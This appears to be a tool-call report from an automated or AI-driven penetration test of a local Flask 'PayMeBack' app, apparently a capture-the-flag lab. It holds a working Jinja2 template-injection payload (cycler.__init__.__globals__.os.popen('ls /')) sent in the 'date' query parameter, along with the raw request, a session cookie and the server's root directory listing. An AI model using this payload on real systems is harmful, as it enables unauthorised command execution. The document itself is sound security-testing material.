# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-6
- **Identifier**: ssti_ls_root_flag
- **Call ID**: 3KurJnaWll0SqStabuchnW0QAdK

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYhjQ.PmTRLKF4NtShW47-RCTVAJ3i9gE'
https: auto
method: GET
query-params: date={{ cycler.__init__.__globals__.os.popen('ls /').read() }}
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/remind
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:5003/remind)
[info] request packet (488 bytes):
GET /remind?date=%7B%7B+cycler.__init__.__globals__.os.popen%28%27ls+%2F%27%29.read%28%29+%7D%7D HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYhjQ.PmTRLKF4NtShW47-RCTVAJ3i9gE


[info] remote 127.0.0.1:5003 is open
[info] dns: 343ns, connect: 563.976µs, server: 20.544284ms, total: 32.113403ms
[info] response: HTTP/1.1 200 OK (body size: 1596)
[info] response packet [size:1785] saved to /home/djx/yakit-projects/temp/http-response-2495454409.txt
[info] response packet (1785 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.17
Date: Tue, 15 Dec 2026 13:57:05 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Connection: close
Content-Length: 1596

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Reminder </title>
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css"> 
</head>
<body>
    <nav class="navbar navbar-expand-lg navbar-dark bg-dark">
        <a class="navbar-brand" href="/transactions">PayMeBack</a>
        <div class="collapse navbar-collapse" id="navbarNav">
            <ul class="navbar-nav">
                
                <li class="nav-item">
                    <a class="nav-link" href="/transactions">Transactions</a>
                </li>
                <li class="nav-item">
                    <a class="nav-link" href="/add_transaction">Add Transaction</a>
                </li>
                <li class="nav-item">
                    <a class="nav-link" href="/logout">Logout</a>
                </li>
                
            </ul>
        </div>
    </nav>
    <div class="container mt-4">
        
<h2>Reminder</h2>
<div class="alert alert-info">
    <p> 
    Reminder will be sent on app
bin
boot
dev
etc
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var

    </p>
</div>
<a href="/transactions">Back to Transactions</a>

    </div>
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.9.2/dist/umd/popper.min.js"></script>
    <script src="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
</body>
</html>
``````````

## STDERR

(empty)
